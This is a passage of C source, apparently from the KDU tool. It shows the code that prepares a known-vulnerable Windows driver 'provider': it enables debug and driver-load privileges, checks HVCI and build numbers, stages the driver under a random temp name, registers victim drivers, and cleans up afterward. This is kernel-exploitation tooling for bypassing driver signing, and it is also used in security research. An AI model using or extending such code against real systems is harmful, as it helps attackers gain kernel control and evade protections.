        if (provLoadData->DriverName == NULL ||
            provLoadData->DriverName[0] == 0 ||
            provLoadData->DeviceName == NULL ||
            provLoadData->DeviceName[0] == 0 ||
            provLoadData->SupportedShellFlags == 0)
        {
            supPrintfEvent(kduEventError,
                "[!] Provider entry %lu is incomplete (no usable database), abort\r\n",
                provLoadData->ProviderId);
            break;
        }

        prov = &g_KDUProviders[providerId];
        prov->LoadData = provLoadData;

        if (ShellCodeVersion != KDU_SHELLCODE_NONE) {
            if (!KDUIsSupportedShell(ShellCodeVersion, provLoadData->SupportedShellFlags)) {
                supPrintfEvent(kduEventError,
                    "[!] Selected shellcode %lu is not supported by this provider (supported mask: 0x%08x), abort\r\n",
                    ShellCodeVersion, provLoadData->SupportedShellFlags);
                break;
            }
        }

        ntStatus = supGetFirmwareType(&fmwType);
        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Failed to query firmware type", ntStatus);
        }
        else {
            supPrintfEvent(kduEventNone, "[+] Firmware type (%s)\r\n",
                KDUFirmwareToString(fmwType));
        }

        //
        // Show provider info.
        //
        supPrintfEvent(kduEventInformation, "[+] Provider: \"%ws\", Name \"%ws\"\r\n",
            provLoadData->Description,
            provLoadData->DriverName);

        //
        // Check HVCI support.
        //
        if (HvciEnabled && provLoadData->SupportHVCI == 0) {

            supPrintfEvent(kduEventError,
                "[!] Abort: selected provider does not support HVCI\r\n");

            break;
        }

        //
        // Check current Windows NT build number.
        //

        if (NtBuildNumber < provLoadData->MinNtBuildNumberSupport) {

            supPrintfEvent(kduEventError,
                "[!] Abort: selected provider require newer Windows NT version\r\n");

            break;
        }

        //
        // Let it burn if they want.
        //

        if (provLoadData->MaxNtBuildNumberSupport != KDU_MAX_NTBUILDNUMBER) {
            if (NtBuildNumber > provLoadData->MaxNtBuildNumberSupport) {

                supPrintfEvent(kduEventError,
                    "[!] Warning: selected provider may not work on this Windows NT version\r\n");

            }
        }

        if (!KDUProviderVerifyActionType(prov, ActionType))
            break;

        ntStatus = supEnablePrivilege(SE_DEBUG_PRIVILEGE, TRUE);
        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Abort: SeDebugPrivilege is not assigned!", ntStatus);
            break;
        }

        ntStatus = supEnablePrivilege(SE_LOAD_DRIVER_PRIVILEGE, TRUE);
        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Abort: SeLoadDriverPrivilege is not assigned!", ntStatus);
            break;
        }

        if (provLoadData->UseSymbols) {
            if (!symInit()) {
                break;
            }
        }

        //
        // Allocate KDU_CONTEXT structure and fill it with data.
        //
        Context = (KDU_CONTEXT*)supHeapAlloc(sizeof(KDU_CONTEXT));
        if (Context == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Abort: could not allocate provider context\r\n");

            break;
        }

        Context->Provider = prov;

        if (Context->Provider->Callbacks.ValidatePrerequisites)
            if (!Context->Provider->Callbacks.ValidatePrerequisites(Context))
            {
                supHeapFree(Context);
                Context = NULL;

                supPrintfEvent(kduEventError,
                    "[!] Abort: provider prerequisites are not meet\r\n");

                break;
            }

        if (provLoadData->NoVictim) {
            Context->Victim = NULL;
        }
        else {
            victimId = prov->LoadData->VictimId;
            if (victimId >= KDU_VICTIM_MAX)
                victimId = KDU_VICTIM_DEFAULT;

            Context->Victim = &g_KDUVictims[victimId];
        }

        //
        // Extract the vulnerable driver under a random name in %TEMP% instead
        // of the current directory. The file is overwritten and removed after
        // the driver is unloaded.
        //
        Context->DriverFileName = (LPWSTR)supHeapAlloc((MAX_PATH * 2) * sizeof(WCHAR));
        if (Context->DriverFileName == NULL) {
            supHeapFree(Context);
            Context = NULL;
        }
        else {

            Context->ShellVersion = ShellCodeVersion;
            Context->NtBuildNumber = NtBuildNumber;
            Context->ModuleBase = moduleBase;
            Context->NtOsBase = supGetNtOsBase();
            Context->MaximumUserModeAddress = supQueryMaximumUserModeAddress();
            Context->MemoryTag = supSelectNonPagedPoolTag();

            //
            // The staging path must be a real local path: a failure or a UNC
            // %TEMP% (redirected share) would put the driver on the network and
            // break the file cleanup contract.
            //
            if (!supBuildRandomTempFile(L".tmp",
                Context->DriverFileName,
                MAX_PATH * 2) ||
                Context->DriverFileName[1] != L':' ||
                Context->DriverFileName[2] != L'\\')
            {
                supPrintfEvent(kduEventError,
                    "[!] Unable to build a local temporary path, abort\r\n");

                supHeapFree(Context->DriverFileName);
                Context->DriverFileName = NULL;
                supHeapFree(Context);
                Context = NULL;

                break;
            }

            if (Context->Provider->Callbacks.StartVulnerableDriver(Context)) {

                Context->ProviderState = StateLoaded;

                //
                // Register (unlock, send love letter, whatever this provider want first) driver.
                //
                if ((PVOID)Context->Provider->Callbacks.RegisterDriver) {

                    PVOID regParam;

                    if (provLoadData->NoVictim) {
                        regParam = (PVOID)Context;
                    }
                    else {
                        regParam = UlongToPtr(provLoadData->ResourceId);
                    }

                    if (!Context->Provider->Callbacks.RegisterDriver(
                        Context->DeviceHandle,
                        regParam))
                    {

                        supShowWin32Error("[!] Cannot register provider driver", GetLastError());

                        //
                        // This is hard error for some providers, abort execution.
                        //
                        KDUFallBackOnLoad(&Context);

                    }
                }

            }
            else {

                //
                // Roll back everything this attempt created: device handle,
                // loaded driver, service key and the staged driver file.
                //
                supPrintfEvent(kduEventError,
                    "[!] Provider start failed, rolling back\r\n");

                if (Context->DeviceHandle) {
                    NtClose(Context->DeviceHandle);
                    Context->DeviceHandle = NULL;
                }

                if (Context->bLoadedByUs) {
                    Context->Provider->Callbacks.StopVulnerableDriver(Context);
                }
                else if (Context->DriverFileName) {
                    supSecurelyDeleteFile(Context->DriverFileName);
                }

                supHeapFree(Context->DriverFileName);
                supHeapFree(Context);
                Context = NULL;
            }

        }

    } while (FALSE);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return Context;
}

/*
* KDUProviderRelease
*
* Purpose:
*
* Release Provider context, free resources and unload driver.
*
*/
VOID WINAPI KDUProviderRelease(
    _In_ KDU_CONTEXT * Context)
{
    FUNCTION_ENTER_MSG(__FUNCTION__);

    if (Context) {

        //
        // Release the victim first. It is an independent driver and has to be
        // unloaded even when the provider path failed in the middle.
        //
        if (Context->bVictimLoaded && Context->Victim) {
            VpRelease(Context->Victim, NULL);
            Context->bVictimLoaded = FALSE;
        }

        if (Context->ProviderState == StateLoaded) {

            //
            // Unregister driver if supported.
            //
            if ((PVOID)Context->Provider->Callbacks.UnregisterDriver) {
                Context->Provider->Callbacks.UnregisterDriver(
                    Context->DeviceHandle,
                    (PVOID)Context);
            }

            if (Context->DeviceHandle) {
                NtClose(Context->DeviceHandle);
                Context->DeviceHandle = NULL;
            }

            //
            // Call the stop callback for every instance this run owns. A
            // provider that cannot unload its driver still has to drop the
            // service key and staged file, which its stop callback does.
            // A foreign instance of a no-unload provider is left untouched.
            //
            if (Context->Provider->LoadData != NULL &&
                Context->Provider->LoadData->NoUnloadSupported &&
                !Context->bLoadedByUs)
            {
                supPrintfEvent(kduEventInformation,
                    "[~] This driver does not support unload procedure, reboot PC to get rid of it\r\n");
            }
            else {
                Context->Provider->Callbacks.StopVulnerableDriver(Context);
            }

            Context->ProviderState = StateUnloaded;
        }

        if (Context->DriverFileName) {
            supHeapFree(Context->DriverFileName);
            Context->DriverFileName = NULL;
        }

        //
        // Free provider specific globals.
        //
        if (Context->Provider->LoadData != NULL &&
            Context->Provider->LoadData->UseSuperfetch)
        {
            supFreeSuperfetchMemoryMapCache();
        }

        supHeapFree(Context);
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);
}

/*
* KDUValidatePrerequisitesForSuperfetch
*
* Purpose:
*
* Enable privilege for superfetch aware provider.
*
*/
BOOL WINAPI KDUValidatePrerequisitesForSuperfetch(
    _In_ PKDU_CONTEXT Context)
{
    BOOLEAN oldValue = FALSE;
    NTSTATUS ntStatus;

    //
    // Only for superfetch aware providers.
    //
    if (Context->Provider->LoadData->UseSuperfetch) {

        //
        // Only enable privilege, defer map building.
        //
        ntStatus = RtlAdjustPrivilege(SE_PROF_SINGLE_PROCESS_PRIVILEGE, TRUE, FALSE, &oldValue);
        if (!NT_SUCCESS(ntStatus)) {
            supPrintfEvent(kduEventError,
                "[-] Failed to enable SE_PROF_SINGLE_PROCESS_PRIVILEGE (0x%lX)\r\n", ntStatus);
            return FALSE;
        }

        supPrintfEvent(kduEventInformation,
            "[+] Superfetch prerequisites validated, SE_PROF_SINGLE_PROCESS_PRIVILEGE adjusted\r\n");

    }
    return TRUE;
}
